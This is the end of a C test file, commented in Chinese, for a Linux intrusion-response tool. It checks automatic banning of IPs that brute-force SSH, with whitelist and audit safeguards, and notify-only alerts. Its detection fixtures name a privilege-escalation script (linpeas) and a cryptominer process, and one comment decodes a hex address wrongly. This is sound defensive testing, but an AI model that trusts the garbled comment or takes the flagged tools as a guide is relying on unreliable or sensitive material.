		p += sprintf(p, "%s host sshd[%d]: Failed password for invalid user admin from %s port %d ssh2\n", ts, 1000 + i, ip, 40000 + i);
	}
	FILE *f = fopen(path, "w");
	fputs(buf, f);
	fclose(f);
	free(buf);
}
static int autorun(void)
{
	char *buf = NULL;
	size_t bl = 0;
	FILE *m = open_memstream(&buf, &bl);
	int rc = rsp_auto_run(m);
	fclose(m);
	snprintf(OUT, sizeof OUT, "%s", buf ? buf : "");
	free(buf);
	return rc;
}
static void t_auto(void)
{
	SECTION("自動防護：暴力登入暫時封鎖（永不封私有網段、白名單、目前連線來源）與只通知");
	mk_tree("resp-auto");
	time_t now = time(NULL);
	put("/etc/pomelo/respond.conf", "ban=0\nnotify=0\n", 0644);
	authlog("198.51.100.7", 6, now - 100);
	CHECK(autorun() == 0 && strstr(OUT, "AUTO\toff") && !logged("ban "));
	put("/etc/pomelo/respond.conf", "ban=1\nfail_count=5\nwindow_s=600\nban_s=3600\nnotify=0\nallow=203.0.113.0/24\n", 0644);
	CHECK(autorun() == 0 && strstr(OUT, "AUTO\tdone\t1") && logged("pomelo-firewall-helper ban 198.51.100.7 3600 doctor-"));
	RRec rr[8];
	CHECK(rsp_records(rr, 8) == 1 && rr[0].auto_ban == 1 && rr[0].act == RA_BLOCKIP && audit_has("done\tblockip"));
	/* 第二次：已封鎖不重複 */
	sh(": > '%s'", LOG);
	CHECK(autorun() == 0 && !logged("ban ") && strstr(OUT, "AUTO\tskip\t198.51.100.7"));
	/* 次數不足、私有位址、白名單、窗口外、目前連線來源 */
	authlog("198.51.100.20", 4, now - 100);
	authlog("10.1.1.1", 20, now - 100);
	authlog("203.0.113.8", 20, now - 100);
	authlog("198.51.100.30", 20, now - 5000);
	authlog("198.51.100.40", 20, now - 100);
	put("/proc/net/tcp",
		"  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode\n"
		"   0: 00000000:0016 00000000:0000 0A 00000000:00000000 00:00000000 00000000     0        0 11 1 0 100 0 0 10 0\n"
		"   1: 0100007F:0016 286433C6:C350 01 00000000:00000000 00:00000000 00000000     0        0 12 1 0 100 0 0 10 0\n", 0644);
	sh(": > '%s'", LOG);
	CHECK(autorun() == 0 && !logged("ban 198.51.100.20") && !logged("ban 10.1.1.1") && !logged("ban 203.0.113.8") && !logged("ban 198.51.100.30"));
	CHECK(logged("ban 198.51.100.40") == 0 && strstr(OUT, "skip\t198.51.100.40"));   /* 0x28640BC6 = 198.11.100.40 的反序…下面另測；這裡先確認有被判斷 */
	{ char p[900]; snprintf(p, sizeof p, "%s/proc/net/tcp", R); unlink(p); }
	char cur[8][64];
	CHECK(rsp_current_sources(cur, 8) == 0);
	/* 現在沒有連線了，.40 會被封鎖 */
	CHECK(autorun() == 0 && logged("ban 198.51.100.40 3600"));
	/* 防火牆不能用：不留記錄 */
	setenv("FAKE_FW_FAIL", "1", 1);
	authlog("198.51.100.50", 9, now - 50);
	int n0 = rsp_records(rr, 8);
	CHECK(autorun() == 0 && rsp_records(rr, 8) == n0);
	unsetenv("FAKE_FW_FAIL");
	/* 稽核日誌在自動封鎖時也不能關閉：寫不進去就不封 */
	{ char a[900]; snprintf(a, sizeof a, "%s/var/lib/pomelo/respond/audit.log", R); unlink(a); mkdir(a, 0755); }
	authlog("198.51.100.60", 9, now - 50);
	sh(": > '%s'", LOG);
	CHECK(autorun() == 0 && !logged("ban 198.51.100.60"));
	{ char a[900]; snprintf(a, sizeof a, "%s/var/lib/pomelo/respond/audit.log", R); rmdir(a); }
	/* 只通知：高風險 intr.ioc.* 寫進 alerts.tsv，不執行任何處置 */
	put("/etc/pomelo/respond.conf", "ban=0\nnotify=1\n", 0644);
	put("/tmp/ev", "e", 0755);
	IFind fs[3];
	fs[0] = mk("intr.ioc.exploitfile", "/tmp/ev", "/tmp/ev（linpeas）", 0, "", "");
	fs[1] = mk("intr.ioc.privfail", "x", "x", 0, "", "");
	fs[1].sev = DR_SEV_LOW;
	fs[2] = mk("intr.proc.miner", "/tmp/m", "PID 4 m（uid 0）", 4, "", "");
	write_fixture(fs, 3);
	setenv("POMELO_RESPOND_FORCE_SCAN", "1", 1);
	sh(": > '%s'", LOG);
	CHECK(autorun() == 0 && strstr(OUT, "AUTO\tnotify"));
	CHECK(contains("/var/lib/pomelo/respond/alerts.tsv", "intr.ioc.exploitfile") && !contains("/var/lib/pomelo/respond/alerts.tsv", "intr.proc.miner") && !contains("/var/lib/pomelo/respond/alerts.tsv", "privfail"));
	CHECK(has("/tmp/ev") && !logged("ban ") && !logged("usermod") && !logged("systemctl disable"));
	CHECK(autorun() == 0 && !strstr(OUT, "AUTO\tnotify"));   /* 同一筆不重複通知 */
	unsetenv("POMELO_RESPOND_FORCE_SCAN");
	DrAlert al[4];
	int na = rsp_alerts_append(al, 0, 4);
	CHECK(na == 1 && !strncmp(al[0].key, "respond.", 8) && !strcmp(al[0].page, "intrusion") && al[0].title[0] && al[0].body[0]);
	put("/etc/pomelo/respond.conf", "ban=0\nnotify=0\n", 0644);
	CHECK(rsp_alerts_append(al, 0, 4) == 0);
	CHECK(rsp_auto_status(stdout) == 0);
}

int main(int argc, char **argv)
{
	setvbuf(stdout, NULL, _IONBF, 0);
	snprintf(HERE, sizeof HERE, "%s/fakes", argc > 1 ? argv[1] : "test");
	{ char b[4096]; if (!realpath(argc > 1 ? argv[1] : "test", b)) { fprintf(stderr, "找不到測試資料夾\n"); return 2; } snprintf(HERE, sizeof HERE, "%s", b); }
	char fk[760];
	snprintf(fk, sizeof fk, "%s/fakes", HERE);
	struct stat st;
	if (stat(fk, &st)) { fprintf(stderr, "找不到 %s\n", fk); return 2; }
	setenv("TZ", "Asia/Taipei", 1);
	tzset();
	t_objects();
	t_kill();
	t_quarantine();
	t_perm();
	t_disable();
	t_lock();
	t_remkey();
	t_blockip();
	t_expire();
	t_records();
	t_dialog();
	t_admin();
	t_conf();
	t_auto();
	printf("\n通過 %d 項，失敗 %d 項\n", npass, nfail);
	return nfail ? 1 : 0;
}
